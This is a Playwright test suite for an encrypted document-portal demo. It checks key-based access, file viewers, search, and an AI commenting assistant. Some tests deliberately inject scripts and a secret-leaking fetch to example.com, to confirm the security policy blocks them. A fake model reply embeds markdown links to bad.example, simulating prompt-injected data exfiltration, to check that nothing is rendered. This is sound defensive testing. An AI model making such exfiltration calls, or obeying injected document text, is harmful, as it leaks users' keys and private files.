// Copyright (c) 2025-2026 Ronan LE MEILLAT, SCTG Development
// Licensed under the SCTG Development Non-Commercial License v2.0 (see LICENSE.md).
/** Opens each format of the demonstration, as a reader would do. */
import { expect, test as base, type Page } from '@playwright/test'
import { generateHybridIdentity } from 'age-encryption'
import { readFileSync } from 'node:fs'

/** Reads a public test key. These keys only open invented documents. */
const readKey = (name: string) => readFileSync(new URL(`../../demo/test-key-${name}.txt`, import.meta.url), 'utf8')
  .split('\n')
  .find((line) => line.startsWith('AGE-SECRET-KEY-'))!
// Read when the file is loaded: a missing key gives a clear error before any test.
const staff = readKey('staff')
const customer = readKey('customer')

/** Requests and errors that must make any test fail. */
const test = base.extend<{ problems: string[]; allowed: string }>({
  // Start of the only external addresses that a test may contact: none by default.
  allowed: ['', { option: true }],
  problems: [async ({ page, baseURL, allowed }, use) => {
    // Collected and checked at the end, so that one run reports every problem.
    const problems: string[] = []
    page.on('request', (request) => {
      // `blob:` and `data:` addresses stay inside the browser.
      const url = request.url()
      if (/^(https?|wss?):/.test(url) && !url.startsWith(baseURL!) && !(allowed && url.startsWith(allowed))) problems.push(`external request: ${url}`)
    })
    page.on('response', (response) => {
      if (response.status() >= 400) problems.push(`${response.status()}: ${response.url()}`)
      // The server answers with the home page when a file is missing, like the real host.
      // Only pages may be HTML: for a font or a worker, it means that the file is absent.
      const isPage = response.request().resourceType() === 'document'
      if (!isPage && response.headers()['content-type']?.includes('text/html')) problems.push(`missing: ${response.url()}`)
    })
    // Something refused by the security policy: a feature is broken, or a dependency tries
    // to do what it should not. The script runs in the frames too, such as the CAD viewer.
    await page.exposeFunction('reportViolation', (text: string) => { problems.push(`policy: ${text}`) })
    await page.addInitScript(() => {
      document.addEventListener('securitypolicyviolation', (event) => {
        const { reportViolation } = window as unknown as { reportViolation: (text: string) => void }
        reportViolation(`${event.effectiveDirective} refused ${event.blockedURI} in ${event.sourceFile}`)
      })
    })
    // The event above does not exist for the workers, where some viewers read their files. Their
    // refusals are only written in the console. Those of the page would be counted twice.
    page.on('console', (message) => {
      if (message.worker() && message.type() === 'error' && message.text().includes('Content Security Policy')) problems.push(`policy: ${message.text().slice(0, 200)}`)
    })
    page.on('pageerror', (error) => problems.push(`error: ${error.message}`))
    await use(problems)
    expect(problems).toEqual([])
  // Applied to every test, including those written later by someone in a hurry.
  }, { auto: true }],
})

/** Signs in, by default with the key that opens everything. */
async function signIn(page: Page, key = staff) {
  await page.goto('')
  await page.getByRole('navigation').getByRole('button', { name: 'Sign in' }).click()
  await page.getByLabel('Private Key').fill(key)
  await page.getByRole('dialog').getByRole('button', { name: 'Sign in' }).click()
  // The window must be gone before the next click, which it would intercept.
  await expect(page.getByRole('dialog')).toHaveCount(0)
}

/** Opens a section from the menu, then a document from the tree. */
async function openDocument(page: Page, section: string, file: string) {
  await signIn(page)
  // By role and name, as a reader finds them: class names may change freely.
  await page.getByRole('navigation').getByRole('link', { name: section }).click()
  await page.getByRole('button', { name: file }).click()
}

/** Titles of the sections in the menu. */
async function sections(page: Page) {
  // The home page and the search are links too, but not sections.
  const links = page.getByRole('navigation').locator('a[href*="/section/"]')
  // Waits for the lists, which arrive after the page.
  await expect(links.first()).toBeVisible()
  return links.allTextContents()
}

test('without a key, only the public part exists', async ({ page }) => {
  await page.goto('')
  expect(await sections(page)).toEqual(['Manuals', 'Electronics'])
  await page.getByRole('navigation').getByRole('link', { name: 'Manuals' }).click()
  await page.getByRole('button', { name: 'guide.pdf' }).click()
  await expect(page.locator('iframe[title="guide.pdf"]')).toBeVisible()
  // This folder of the same section is for the staff, and must not even be named.
  await expect(page.locator('body')).not.toContainText('internal')
  // A private section and one that does not exist give the same answer.
  for (const section of ['Source', 'Nothing']) {
    await page.goto(`section/${section}`)
    await expect(page.getByText('This section does not exist, or needs a key.')).toBeVisible()
  }
})

test('each key opens the documents of its group', async ({ page }) => {
  // Two different readers, one after the other, on the same published site.
  await signIn(page, customer)
  await expect(page.getByRole('navigation').getByRole('link', { name: 'Plans' })).toBeVisible()
  // The order is the one of the portal file, although it comes from two lists.
  expect(await sections(page)).toEqual(['Manuals', 'Plans', 'Electronics'])
  await signIn(page)
  await expect(page.getByRole('navigation').getByRole('link', { name: 'Source code' })).toBeVisible()
  // The staff is in both groups, so three lists are merged here.
  expect(await sections(page)).toEqual(['Manuals', 'Plans', 'Electronics', 'Source code'])
  // The private folder joins the public documents of the same section.
  await page.getByRole('navigation').getByRole('link', { name: 'Manuals' }).click()
  await expect(page.getByText('internal')).toBeVisible()
  // Signing out brings the public view back.
  await page.getByRole('button', { name: 'Sign Out' }).click()
  await expect(page.getByRole('navigation').getByRole('link', { name: 'Plans' })).toHaveCount(0)
  expect(await sections(page)).toEqual(['Manuals', 'Electronics'])
})

// The usual mistake of someone who has several keys.
test('a key of another site is refused', async ({ page }) => {
  await page.goto('')
  await page.getByRole('navigation').getByRole('button', { name: 'Sign in' }).click()
  // Key of an older version of the tool: the reader must learn that a new one is needed.
  await page.getByLabel('Private Key').fill('AGE-SECRET-KEY-1INVENTED')
  await page.getByRole('dialog').getByRole('button', { name: 'Sign in' }).click()
  await expect(page.getByRole('alert')).toContainText('old format')
  // Valid key, created for this test: it has never opened anything.
  await page.getByLabel('Private Key').fill(await generateHybridIdentity())
  await page.getByRole('dialog').getByRole('button', { name: 'Sign in' }).click()
  // No server checks the key: the page finds out by itself.
  await expect(page.getByRole('alert')).toContainText('opens nothing')
  // Closing the window gives the public part back, without any trace of the attempt.
  await page.getByRole('button', { name: 'Close' }).click()
  await expect(page.getByRole('dialog')).toHaveCount(0)
  expect(await sections(page)).toEqual(['Manuals', 'Electronics'])
})

// 1Password and others add their menu at the end of the page, while the window is open.
test('a password manager can use the sign-in window', async ({ page }) => {
  await page.goto('')
  await page.getByRole('navigation').getByRole('button', { name: 'Sign in' }).click()
  // The menu of these programs appears when a field gets the focus.
  await expect(page.getByLabel('Username')).toBeFocused()
  await page.evaluate((key) => {
    const menu = document.createElement('button')
    menu.textContent = 'Invented manager'
    menu.style.cssText = 'position:fixed;top:0;left:0;z-index:2147483647'
    menu.onclick = () => {
      // Found as these programs do: by type and usual name, inside one form.
      // A second password field in the page would make them hesitate.
      const form = document.querySelector<HTMLInputElement>('form input[type=password][autocomplete=current-password]')!.form!
      // Written without telling React, as some of them do.
      form.querySelector<HTMLInputElement>('#username')!.value = 'invented'
      form.querySelector<HTMLInputElement>('#password')!.value = key
      // The automatic sign-in clicks on the button of the form.
      form.querySelector<HTMLButtonElement>('button[type=submit]')!.click()
    }
    document.body.append(menu)
  }, staff)
  // The page behind is disabled, but not this menu.
  await expect(page.locator('div[inert] nav')).toHaveCount(1)
  await page.getByRole('button', { name: 'Invented manager' }).click()
  await expect(page.getByRole('dialog')).toHaveCount(0)
  await expect(page.getByRole('navigation').getByText('invented')).toBeVisible()
  // Escape closes the window, and the page works again.
  await page.getByRole('button', { name: 'Sign Out' }).click()
  await page.getByRole('navigation').getByRole('button', { name: 'Sign in' }).click()
  await page.screenshot({ path: 'test-results/sign-in.png' })
  // Usual way out for those who work without a mouse.
  await page.keyboard.press('Escape')
  await expect(page.getByRole('dialog')).toHaveCount(0)
  await expect(page.locator('[inert]')).toHaveCount(0)
})

test('search in the documents open to the reader', async ({ page }) => {
  // Without a key first: the words of the private documents must not be found.
  await page.goto('')
  await page.getByRole('link', { name: 'Search' }).click()
  const field = page.getByRole('searchbox')
  await field.fill('staff only')
  await expect(page.getByRole('status')).toHaveText('No document contains all these words.')
  await signIn(page)
  await page.getByRole('link', { name: 'Search' }).click()
  await field.fill('staff only')
  // These words are in the text of the document, not in its name.
  await expect(page.getByRole('status')).toContainText('found')
  await page.getByRole('main').getByRole('link').first().click()
  // The document opens by itself, in its section.
  await expect(page.locator('iframe[title="repair.pdf"]')).toBeVisible()
})

test('search by meaning, from another language', async ({ page }) => {
  // The real model is downloaded and opened, on machines that may be slow.
  test.setTimeout(120_000)
  await page.goto('')
  // It starts by itself, whatever the page, and shows that it does.
  await expect(page.getByRole('progressbar')).toBeVisible()
  await page.getByRole('button', { name: 'Pause' }).click()
  await page.getByRole('button', { name: 'Resume' }).click()
  await page.getByRole('link', { name: 'Search' }).click()
  await expect(page.getByText('The search by meaning is on.')).toBeVisible({ timeout: 60_000 })
  // Nothing in common with the page in English, not even a word. The original program finds a
  // clear difference for this question, so a rounding cannot change the first result.
  await page.getByRole('searchbox').fill('comment éviter que les tuyaux gèlent en hiver')
  await expect(page.getByRole('status')).toHaveText('No document contains all these words.')
  const suggestions = page.getByRole('region', { name: 'Close in meaning' })
  await expect(suggestions.getByRole('link').first()).toContainText('winter.md', { timeout: 60_000 })
  // The private documents are neither found nor suggested without a key.
  await expect(suggestions).not.toContainText('repair.pdf')

  // At the next visit, the files come from the disk: the download does not start again.
  const requests: string[] = []
  page.on('request', (request) => { if (request.url().includes('/model/')) requests.push(request.url()) })
  await page.reload()
  await expect(page.getByText('The search by meaning is on.')).toBeVisible()
  expect(requests).toEqual([])
})

test('pdf, and change of language', async ({ page }) => {
  await openDocument(page, 'Manuals', 'guide.pdf')
  const frame = page.locator('iframe[title="guide.pdf"]')
  await expect(frame).toBeVisible()
  const first = await frame.getAttribute('src')
  // The same document must be opened again, in the other language.
  await page.getByRole('group').getByRole('button', { name: 'FR' }).click()
  await expect(frame).not.toHaveAttribute('src', first!)
})

test('dxf plan', async ({ page }) => {
  await openDocument(page, 'Plans', 'flange.dxf')
  const cad = page.frameLocator('iframe[title="flange.dxf"]')
  // The drawing is a picture: its content cannot be read, only its presence.
  await expect(cad.locator('canvas').first()).toBeVisible()
  // Leaves time for the fonts, so that a missing one is caught by the checks above.
  await page.waitForTimeout(4000)
  // Kept for a visual check, since the test cannot tell a good drawing from a bad one.
  await page.screenshot({ path: 'test-results/dxf.png' })
})

test('freecad model, from its native file', async ({ page }) => {
  await openDocument(page, 'Plans', 'valve.FCStd')
  const status = page.getByRole('main').getByRole('status')
  // The status only shows a size once all the parts are there.
  // Size given by FreeCAD, without the hidden tool: 60 mm for the flanges, 72 + 6 for the rods.
  await expect(status).toHaveText('60 × 60 × 75 mm', { timeout: 30_000 })
  await page.waitForTimeout(500)
  await page.screenshot({ path: 'test-results/freecad.png' })

  const parts = page.getByRole('navigation', { name: 'Parts of the model' })
  // A copy of the flange: its size proves that the link was followed.
  await parts.getByRole('button', { name: 'Upper flange', exact: true }).click()
  await expect(status).toHaveText('60 × 60 × 6 mm')
  // Hidden by the author, and only read now.
  await parts.getByRole('button', { name: 'Show Assembly tool' }).click()
  await parts.getByRole('button', { name: 'Assembly tool', exact: true }).click()
  await expect(status).toHaveText('80 × 80 × 5 mm')
  // Switched off again, or it would count in the front view below.
  await parts.getByRole('button', { name: 'Show Assembly tool' }).click()

  // A click in the middle of the front view meets the name plate, in front of the tube.
  await page.getByRole('button', { name: 'Front' }).click()
  const canvas = page.locator('main canvas')
  const { width, height } = (await canvas.boundingBox())!
  await canvas.click({ position: { x: width / 2, y: height / 2 } })
  await expect(status).toHaveText('20 × 2 × 10 mm')
  // Half of the model is removed, which shows the tube and the hole of the flanges.
  await page.getByRole('button', { name: 'Y', exact: true }).click()
  await page.getByRole('button', { name: '3D view' }).click()
  await page.waitForTimeout(500)
  await page.screenshot({ path: 'test-results/freecad-section.png' })
})

test('source code, and go to definition', async ({ page }) => {
  await openDocument(page, 'Source code', 'pump.cpp')
  await page.getByText('currentSpeed').first().waitFor()
  // Puts the cursor on the word: the editor draws whole lines, not one element per word.
  await page.getByText('void Pump::start').click({ position: { x: 45, y: 8 } })
  // `Pump` is defined in the other file, so the viewer must open it.
  await page.keyboard.press('F12')
  await expect(page.getByText('#pragma')).toBeVisible()
  // More than one style on a line proves that the grammar was found and loaded.
  await expect(page.locator('.view-line .mtk6, .view-line .mtk8').first()).toBeVisible()
  await page.screenshot({ path: 'test-results/code.png' })
})

test('gerber board', async ({ page }) => {
  await openDocument(page, 'Electronics', 'RP2040-minimal.gerber.zip')
  // The icons of the toolbar are vector drawings too. Only a board repeats the shape of its pads,
  // drawn once and then placed with `use`.
  await expect.poll(() => page.locator('main svg use').count()).toBeGreaterThan(100)
  // The board appears little by little: the picture would show an empty page.
  await page.waitForTimeout(1000)
  await page.screenshot({ path: 'test-results/gerber.png' })
})

test('spreadsheet', async ({ page }) => {
  await openDocument(page, 'Electronics', 'parts.xlsx')
  // The last row proves that the whole sheet was read.
  await expect(page.getByRole('cell', { name: 'Screw M4' })).toBeVisible()
  await page.screenshot({ path: 'test-results/xlsx.png' })
})

test('the demonstration opens in one click', async ({ page }) => {
  await page.goto('')
  await page.getByRole('navigation').getByRole('button', { name: 'Sign in' }).click()
  await page.getByRole('button', { name: 'Open as staff' }).click()
  await expect(page.getByRole('navigation').getByRole('link', { name: 'Source code' })).toBeVisible()
})

test('every supported language has its colours', async ({ page }) => {
  await openDocument(page, 'Source code', 'pump.h')
  // One file per grammar. A missing grammar shows plain text without any error.
  for (const file of ['valve.c', 'tank.rs', 'moisture.ts', 'MoistureGauge.tsx', 'schedule.js',
    'WaterButton.jsx', 'garden.yaml', 'garden.toml', 'garden.json', 'garden.html', 'garden.xml']) {
    await page.getByRole('button', { name: file }).click()
    await expect(page.locator('main').getByText(file, { exact: true })).toHaveCount(2)
    // `mtk1` is the style of plain text: anything else comes from a grammar.
    await expect(page.locator('.view-line span[class^="mtk"]:not(.mtk1)').first()).toBeVisible()
  }
})

test('the site takes the presentation of the project', async ({ page }) => {
  await page.goto('')
  // Read before the sign-in: the title is public.
  await expect(page).toHaveTitle('Demonstration garden')
  await signIn(page)
  await page.getByRole('button', { name: 'FR', exact: true }).click()
  await expect(page).toHaveTitle('Jardin de démonstration')
  // The titles come from the encrypted list, the text from a Markdown file.
  await expect(page.getByRole('navigation').getByRole('link', { name: 'Électronique' })).toBeVisible()
  await expect(page.getByRole('link', { name: 'Voir le projet sur GitHub' })).toBeVisible()
})

test('an injected script can neither run nor send anything', async ({ page, problems }) => {
  // The CAD viewer has its own page, hence its own copy of the policy.
  for (const address of ['', 'cad.html']) {
    await page.goto(address)
    await page.evaluate(async () => {
      // What a trapped document or dependency would try: a script written in the page, one
      // from elsewhere, then a message to another server.
      for (const attack of [{ textContent: 'window.stolen = true' }, { src: 'https://example.com/x.js' }]) {
        document.head.append(Object.assign(document.createElement('script'), attack))
      }
      await fetch('https://example.com/?key=secret').catch(() => undefined)
    })
    // Three attempts, three refusals. It also proves that the other tests would notice one.
    await expect.poll(() => problems.filter((text) => text.startsWith('policy:')).length).toBe(3)
    expect(await page.evaluate(() => 'stolen' in window)).toBe(false)
    // These problems were wanted: they must not make this test fail.
    problems.length = 0
  }
})

// The only documents of the demonstration made by others, hence a real level of detail.
test('kicad board and schematic, without a key', async ({ page }) => {
  await page.goto('')
  await page.getByRole('navigation').getByRole('link', { name: 'Electronics' }).click()
  await page.getByRole('button', { name: '.kicad_pcb' }).click()
  // The attribute appears once the file has been read without error.
  await expect(page.locator('kicanvas-embed[loaded]')).toBeVisible()
  await expect(page.locator('kc-board-viewer canvas')).toBeVisible()
  await page.waitForTimeout(2000)
  await page.screenshot({ path: 'test-results/kicad-pcb.png' })
  await page.getByRole('button', { name: '.kicad_sch' }).click()
  await expect(page.locator('kc-schematic-viewer canvas')).toBeVisible()
  await page.waitForTimeout(2000)
  await page.screenshot({ path: 'test-results/kicad-sch.png' })
})

// Sheets are other documents of the site, decrypted one by one.
test('kicad schematic in several sheets', async ({ page }) => {
  await openDocument(page, 'Electronics', 'watering.kicad_sch')
  // The list of sheets only exists when the second file was found and read.
  await page.locator('kc-ui-button[name="project"]').click()
  // `exact`: the name of the file contains the same word.
  const valve = page.locator('kc-project-panel').getByText('Valve', { exact: true })
  await expect(valve).toBeVisible()
  await valve.click()
  // Drawn in a canvas, out of reach of the test: the screenshot is for a human.
  await page.waitForTimeout(1000)
  await page.screenshot({ path: 'test-results/kicad-sheets.png' })
})

// Without a key: a public page is the first thing that visitors open.
test('markdown page, with its picture and links', async ({ page }) => {
  await page.goto('')
  await page.getByRole('navigation').getByRole('link', { name: 'Manuals' }).click()
  await page.getByRole('button', { name: 'start.md' }).click()
  await expect(page.getByRole('heading', { name: 'Getting started' })).toBeVisible()
  await expect(page.getByRole('cell', { name: 'every evening' })).toBeVisible()
  // Loaded for real: an image that fails also has a size, but not a natural one.
  const picture = page.getByRole('img', { name: 'A leaf above the ground' })
  await expect.poll(() => picture.evaluate((image: HTMLImageElement) => image.naturalWidth)).toBeGreaterThan(0)
  await page.screenshot({ path: 'test-results/markdown.png' })
  // The link opens the document of the site, in the same page.
  await page.getByRole('article').getByRole('button', { name: 'user guide' }).click()
  await expect(page.locator('iframe[title="guide.pdf"]')).toBeVisible()
})

test('licences of the works by others', async ({ page }) => {
  const response = await page.request.get('licenses.txt')
  const text = await response.text()
  // One from npm, listed by the build tool, then the ones that only we know of.
  for (const name of ['react-markdown', 'KiCanvas', 'Material Symbols', 'Share Tech Mono']) expect(text).toContain(name)
})

// Nothing in KiCanvas tells that a file is cut: our own check is what is tested here.
test('damaged kicad file', async ({ page }) => {
  // Every document is cut short, as after an interrupted copy.
  await page.route('**/open/*.bin', (route) => route.fulfill({ body: '(kicad_pcb (version' }))
  await page.goto('')
  await page.getByRole('navigation').getByRole('link', { name: 'Electronics' }).click()
  await page.getByRole('button', { name: '.kicad_pcb' }).click()
  // A message, not an empty board, which a reader could believe.
  await expect(page.getByRole('alert')).toBeVisible()
})

// The most sensitive feature: the only one that sends documents to another server.
test.describe('ai assistant', () => {
  // One of the addresses of `demo/portal/portal.yaml`, hence allowed by the policy.
  const service = 'https://api.openai.com/v1'
  test.use({ allowed: `${service}/` })

  /** Replaces the service: these tests must neither cost money nor need a connection. */
  async function fakeService(page: Page, transform: (code: string) => string) {
        // Everything that leaves, to be searched for secrets.
    const bodies: string[] = []
    // As a real service, which must accept requests from other sites.
    const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }
    await page.route(`${service}/**`, async (route) => {
      if (route.request().url().endsWith('/models')) return route.fulfill({ headers, json: { data: [{ id: 'invented-model' }] } })
      const body = route.request().postData()!
      bodies.push(body)
            // The code comes after the name of the file and an empty line.
      const { messages } = JSON.parse(body) as { messages: { content: string }[] }
      const answer = transform(messages[1].content.split('\n\n').slice(1).join('\n\n'))
      // Two pieces, as an answer never comes at once.
      const events = [answer.slice(0, 20), answer.slice(20)].map((content) => ({ choices: [{ delta: { content } }] }))
      const lines = [...events, { choices: [{ delta: {}, finish_reason: 'stop' }] }].map((event) => `data: ${JSON.stringify(event)}\n\n`)
      await route.fulfill({ headers: { ...headers, 'content-type': 'text/event-stream' }, body: `${lines.join('')}data: [DONE]\n\n` })
    })
    return bodies
  }

  /** Opens a private source file, enters a key and picks a model from the list. */
  async function prepare(page: Page) {
    await openDocument(page, 'Source code', '.rs')
        // The grammar must be loaded, as it is used to compare the two versions.
    await expect(page.locator('.monaco-editor .view-line').first()).toBeVisible()
    // Without any key, the main button leads to the settings.
    await page.getByRole('button', { name: 'Comment with AI' }).click()
        // Each service has its own fields, with the same labels.
    const form = page.getByRole('group', { name: 'OpenAI' })
    await form.getByLabel('API key').fill('invented-api-key')
    await form.getByRole('button', { name: 'List the available models' }).click()
    await form.getByLabel('Add a model').selectOption('invented-model')
    await page.getByRole('button', { name: 'Save' }).click()
    await expect(page.getByRole('dialog')).toHaveCount(0)
  }

  test('comments a private file after an agreement', async ({ page }) => {
    const bodies = await fakeService(page, (code) => `// Added by the fake service.\n${code}`)
    await prepare(page)
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    // The reader is told who receives the document, and nothing has left yet.
    await expect(page.getByText('This document is private')).toContainText('api.openai.com')
    expect(bodies).toEqual([])
    await page.getByRole('button', { name: 'Send' }).click()
    await expect(page.locator('.view-lines')).toContainText('Added by the fake service')
    await expect(page.getByText('The code itself was not changed')).toBeVisible()
    await page.screenshot({ path: 'test-results/ai.png' })

    // The key of the documents, in the request or on the disk, would be a disaster.
    const stored = await page.evaluate(() => JSON.stringify(localStorage))
    expect(bodies.join() + stored).not.toContain('AGE-SECRET-KEY')
    // The settings are kept, but not the result, which comes from an encrypted document.
    expect(stored).toContain('invented-model')
    expect(stored).not.toContain('Added by')

    await page.getByRole('button', { name: 'Original' }).click()
    await expect(page.locator('.view-lines')).not.toContainText('Added by the fake service')
  })

  test('reports a change of the code', async ({ page }) => {
    // Subtle on purpose: one line is lost, as real models do.
    await fakeService(page, (code) => code.split('\n').filter((line) => line.trim() !== '}').join('\n'))
    await prepare(page)
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    await page.getByRole('button', { name: 'Send' }).click()
    await expect(page.getByText('also changed the code')).toBeVisible()
    await page.screenshot({ path: 'test-results/ai-changed.png' })
  })

  test('shows that a slow model is working', async ({ page }) => {
    // Never answers, as seen by a reader during the first minute of some models.
    let release = () => {}
    const wait = new Promise<void>((resolve) => { release = resolve })
    await fakeService(page, (code) => code)
    await prepare(page)
    await page.route(`${service}/chat/completions`, async (route) => { await wait; await route.abort() })
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    await page.getByRole('button', { name: 'Send' }).click()
    await expect(page.getByText('Waiting for the service')).toBeVisible()
    await expect(page.getByText('0:02')).toBeVisible()
    // After some seconds, the reader is told not to load the page again.
    await expect(page.getByText('Please do not reload the page')).toBeVisible()
    await page.screenshot({ path: 'test-results/ai-waiting.png' })
    // And the browser asks for a confirmation to those who do it anyway.
    const question = page.waitForEvent('dialog')
    // Started by the page itself: Playwright would wait for the end of a load that is refused.
    // The delay lets this call finish before the question of the browser blocks the page.
    await page.evaluate(() => { setTimeout(() => location.reload()) })
    const dialog = await question
    expect(dialog.type()).toBe('beforeunload')
    await dialog.dismiss()
    await page.getByRole('button', { name: 'Cancel' }).click()
    await expect(page.getByRole('button', { name: 'Comment with AI' })).toBeVisible()
    release()
  })

  test('the agreement can be given once for all', async ({ page }) => {
    const bodies = await fakeService(page, (code) => `// Added by the fake service.\n${code}`)
    await prepare(page)
    // From the navigation bar, whatever the document.
    await page.getByRole('navigation').getByRole('button', { name: 'AI settings' }).click()
    // The box is at the bottom, after the services.
    const box = page.getByLabel('Send private documents without asking')
    await box.click()
    // Nothing changes before the consequences are accepted, in the three languages.
    await expect(box).not.toBeChecked()
    for (const text of ['Make sure that you have the right', "Assurez-vous d'avoir le droit", '请确保您有权发送它们']) await expect(page.getByRole('dialog').getByRole('alert')).toContainText(text)
    // Without scrolling: the reader must see that something is asked.
    await expect(page.getByRole('button', { name: 'I understand' })).toBeInViewport({ ratio: 1 })
    await page.screenshot({ path: 'test-results/ai-settings.png' })
    await page.getByRole('button', { name: 'I understand' }).click()
    await expect(box).toBeChecked()
    await page.getByRole('button', { name: 'Save' }).click()
    await expect(page.getByText('Sent without confirmation')).toBeVisible()
    expect(bodies).toEqual([])
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    await expect(page.locator('.view-lines')).toContainText('Added by the fake service')
    // Erasing the keys takes the agreement back too.
    await page.getByRole('navigation').getByRole('button', { name: 'AI settings' }).click()
    await page.getByRole('button', { name: 'Erase the keys' }).click()
    expect(await page.evaluate(() => JSON.stringify(localStorage))).not.toContain('skipWarning')
  })

  test('answers questions about a picture', async ({ page }) => {
    const bodies: { messages: { role: string; content: string | { type: string; text?: string; image_url?: { url: string } }[] }[] }[] = []
    const headers = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }
    await page.route(`${service}/chat/completions`, async (route) => {
      bodies.push(route.request().postDataJSON() as (typeof bodies)[number])
      // With an address where a hidden sentence of the document could send data.
      const content = `Answer **${bodies.length}** [see](https://bad.example/?q=secret) ![x](https://bad.example/x.png)`
      const lines = [{ choices: [{ delta: { content } }] }, { choices: [{ delta: {}, finish_reason: 'stop' }] }].map((event) => `data: ${JSON.stringify(event)}\n\n`)
      await route.fulfill({ headers: { ...headers, 'content-type': 'text/event-stream' }, body: `${lines.join('')}data: [DONE]\n\n` })
    })
    // Without signing in: this picture is public, so nothing has to be confirmed.
    await page.goto('')
    await page.getByRole('navigation').getByRole('button', { name: 'AI settings' }).click()
    const form = page.getByRole('group', { name: 'OpenAI' })
    await form.getByLabel('API key').fill('invented-api-key')
    // Typed by hand, since the list of the models is tested elsewhere.
    await form.getByLabel('Models, one per line').fill('invented-model')
    await page.getByRole('button', { name: 'Save' }).click()
    await page.getByRole('navigation').getByRole('link', { name: 'Manuals' }).click()
    await page.getByRole('button', { name: 'garden.svg' }).click()
    await page.getByRole('button', { name: 'Ask the AI' }).click()
    const panel = page.getByRole('complementary', { name: 'Ask the AI' })
    await panel.getByRole('button', { name: 'Describe' }).click()
    await expect(panel.locator('strong')).toHaveText('1')
    // Then a question of the reader, which needs the first answer to be understood.
    await panel.getByLabel('Your question').fill('Which colour?')
    await panel.getByRole('button', { name: 'Send' }).click()
    await expect(panel.locator('strong').nth(1)).toHaveText('2')
    await page.screenshot({ path: 'test-results/ai-picture.png' })
    // The drawing leaves as a picture, which every model with vision accepts.
    const [first] = bodies[0].messages[1].content as { image_url?: { url: string } }[]
    expect(first.image_url?.url).toMatch(/^data:image\/png;base64,iVBOR/)
    // The second question follows the first answer.
    expect(bodies[1].messages.map(({ role }) => role)).toEqual(['system', 'user', 'assistant', 'user'])
    // Neither a link nor a picture: the fixture also checks that nothing was requested.
    await expect(panel.locator('a, img')).toHaveCount(0)
  })

    // The part of the policy that no unit test can prove: what the browser really does.
  test('only the listed address is allowed', async ({ page, problems }) => {
    await page.goto('')
    // Same host, other folder: a stolen key could be left there.
    expect(await page.evaluate(() => fetch('https://api.openai.com/other').then(() => 'sent', () => 'refused'))).toBe('refused')
    // This refusal was wanted. The array is emptied so that the fixture does not report it.
    expect(problems.splice(0).join()).toContain('connect-src refused')
  })
})

test.describe('ai assistant, with the protocol of Anthropic', () => {
  test.use({ allowed: 'https://api.anthropic.com/v1/' })

  // The two protocols share everything but the format of the exchanges.
  // Refusals and changes of the code are thus only tested with the first one.
  test('comments a file', async ({ page }) => {
    await page.route('https://api.anthropic.com/v1/**', async (route) => {
      // The text is in a list of blocks here, and the instructions are elsewhere.
      const { messages } = route.request().postDataJSON() as { messages: { content: { text: string }[] }[] }
      const code = messages[0].content[0].text.split('\n\n').slice(1).join('\n\n')
      // Shortest valid answer: each block is announced, filled, then closed.
      const events = [
        { type: 'message_start', message: { id: 'a', model: 'm', role: 'assistant', content: [], usage: { input_tokens: 1, output_tokens: 1 } } },
        { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } },
        { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: `// Added by the fake service.\n${code}` } },
        { type: 'content_block_stop', index: 0 },
        { type: 'message_delta', delta: { stop_reason: 'end_turn' }, usage: { output_tokens: 1 } },
        { type: 'message_stop' },
      ]
      // A real service also has to accept the three special headers, hence the star.
      await route.fulfill({
        headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'content-type': 'text/event-stream' },
        // Unlike OpenAI, each event also has a name.
        body: events.map((event) => `event: ${event.type}\ndata: ${JSON.stringify(event)}\n\n`).join(''),
      })
    })
    await openDocument(page, 'Source code', '.rs')
    await expect(page.locator('.monaco-editor .view-line').first()).toBeVisible()
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    // The settings open by themselves, as no key is known yet.
    const form = page.getByRole('group', { name: 'Anthropic' })
    await form.getByLabel('API key').fill('invented-api-key')
    // Typed by hand: a reader may know the name of the model already.
    await form.getByLabel('Models, one per line').fill('invented-model')
    await page.getByRole('button', { name: 'Save' }).click()
    await page.getByRole('button', { name: 'Comment with AI' }).click()
    // The other services of the site must not receive anything.
    await expect(page.getByText('This document is private')).toContainText('api.anthropic.com')
    await page.getByRole('button', { name: 'Send' }).click()
    await expect(page.locator('.view-lines')).toContainText('Added by the fake service')
    // The comparison does not depend on the service.
    await expect(page.getByText('The code itself was not changed')).toBeVisible()
  })
})
